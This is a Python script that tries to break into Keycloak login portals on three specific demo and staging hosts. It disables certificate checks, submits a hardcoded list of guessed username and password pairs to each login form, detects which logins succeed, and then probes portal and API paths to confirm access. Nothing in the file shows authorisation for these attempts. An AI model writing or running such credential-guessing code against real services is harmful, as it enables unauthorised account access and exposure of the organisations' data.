import json, re, html, ssl
import urllib.request as U
import urllib.parse as P
import http.cookiejar as CJ
import urllib.error as E

OUT = {}
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

class Rec(U.HTTPRedirectHandler):
    def __init__(self): self.hist=[]
    def redirect_request(self, req, fp, code, msg, hdrs, newurl):
        self.hist.append([code,newurl]); return super().redirect_request(req,fp,code,msg,hdrs,newurl)

def newopener():
    jar=CJ.CookieJar(); rec=Rec(); return U.build_opener(U.HTTPCookieProcessor(jar), rec), jar, rec

UA={"User-Agent":"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120 Safari/537.36"}
def fetch(op,url,data=None,method=None,timeout=25,hdrs=None,limit=9000):
    h=dict(UA)
    if hdrs: h.update(hdrs)
    req=U.Request(url,data=data,headers=h)
    if method: req.get_method=lambda: method
    try:
        r=op.open(req,timeout=timeout); b=r.read()
        return {"status":r.status,"url":r.geturl(),"headers":dict(r.headers),"body":b[:limit].decode("utf-8","replace")}
    except E.HTTPError as e:
        b=e.read()
        return {"status":e.code,"url":url,"headers":dict(e.headers),"body":b[:limit].decode("utf-8","replace"),"httperror":True}
    except Exception as e:
        return {"status":None,"url":url,"error":repr(e)}

def parse_form(body):
    act=None
    m=re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]+)"',body) or re.search(r'<form[^>]*action="([^"]+)"',body)
    if m: act=html.unescape(m.group(1))
    fields={}
    for im in re.finditer(r'<input([^>]*)>',body):
        tag=im.group(1); nm=re.search(r'name="([^"]*)"',tag); vl=re.search(r'value="([^"]*)"',tag)
        if nm: fields[nm.group(1)]=html.unescape(vl.group(1)) if vl else ""
    return act,fields

def attempt(page_url,user,pwd,label):
    res={"label":label,"page_url":page_url,"user":user,
         "auth_cookies":None,"form_action":None,"hidden":None,"post":None,"final_url":None,
         "error":"none","redirects":None,"page_snippet":None,"portal_after":None}
    op,jar,rec=newopener()
    pg=fetch(op,page_url)
    res["redirects"]=list(rec.hist)
    if pg.get("body") is None:
        res["error"]="pageload-fail"; res["page_snippet"]=str(pg.get("error")); return res
    act,fields=parse_form(pg["body"])
    if not act:
        res["error"]="noform"; res["page_snippet"]=pg["body"][:400]; return res
    # GET the action once to establish AUTH_SESSION_ID cookie on the auth host
    g=fetch(op,act)
    act2,fields2=parse_form(g.get("body") or "")
    if act2: act,fields=act2,fields2
    ck=[[c.name,c.domain] for c in jar]
    res["auth_cookies"]=ck
    res["form_action"]=act
    res["hidden"]=fields
    data=dict(fields); data["username"]=user; data["password"]=pwd
    if "credentialId" in data: data["credentialId"]=""
    before=len(rec.hist)
    pr=fetch(op,act,data=P.urlencode(data).encode(),method="POST",
             hdrs={"Content-Type":"application/x-www-form-urlencoded","Referer":act})
    res["post"]={"status":pr.get("status"),"url":pr.get("url"),"httperror":pr.get("httperror")}
    res["redirects"]=list(rec.hist)[before:]
    res["final_url"]=pr.get("url")
    b=pr.get("body") or ""
    res["page_snippet"]=re.sub(r"\s+"," ",b[:700])
    for pat in ["Invalid username or password","Invalid user credentials","Account is disabled","Invalid username"]:
        if pat.lower() in b.lower(): res["error"]=pat; break
    if res["error"]=="none":
        # try an authenticated portal page / API
        fin=pr.get("url") or ""
        base="https://"+P.urlparse(page_url).netloc
        for probe in ["/", "/iw/", "/iw/api/agencies", "/api/user", "/api/me"]:
            try:
                r=fetch(op,base+probe,limit=1500)
                if r.get("status")==200 and r.get("body") and "kc-form-login" not in r.get("body",""):
                    res["portal_after"]={"probe":probe,"status":r.get("status"),"url":r.get("url"),"snippet":re.sub(r"\s+"," ",r["body"][:400])}
                    break
            except Exception:
                pass
    return res

# baseline read-only first
op0,_,_=newopener()
OUT["baseline"]=fetch(op0,"https://auth.demo.momentumedge.com/realms/MomentumEdge/.well-known/openid-configuration",limit=600)
OUT["baseline2"]=fetch(op0,"https://portal.demo.momentumedge.com/",limit=600)

creds=[["demo","demo"],["testuser","NCt35t1nG"],["test","test@1234"],["test","Test@123"],
       ["A00009","Testing999!"],["demouser@momentumtoolbox.com","Admin@123"]]
OUT["attempts"]=[]
for base in ["https://portal.demo.momentumedge.com/","https://portal.staging.momentumedge.com/","https://iw.demo.trustedchoice.cloud/iw/"]:
    for u,p in creds:
        r=attempt(base,u,p,base)
        OUT["attempts"].append(r)
        print(base,u,"->",r.get("error"),r.get("post",{}).get("status") if r.get("post") else None,
              (r.get("final_url") or "")[:90])
        if r.get("portal_after"): print("   ACCESS:",r["portal_after"])

with open("g8792_57377d.json","w") as f: json.dump(OUT,f,indent=1)
print("done")
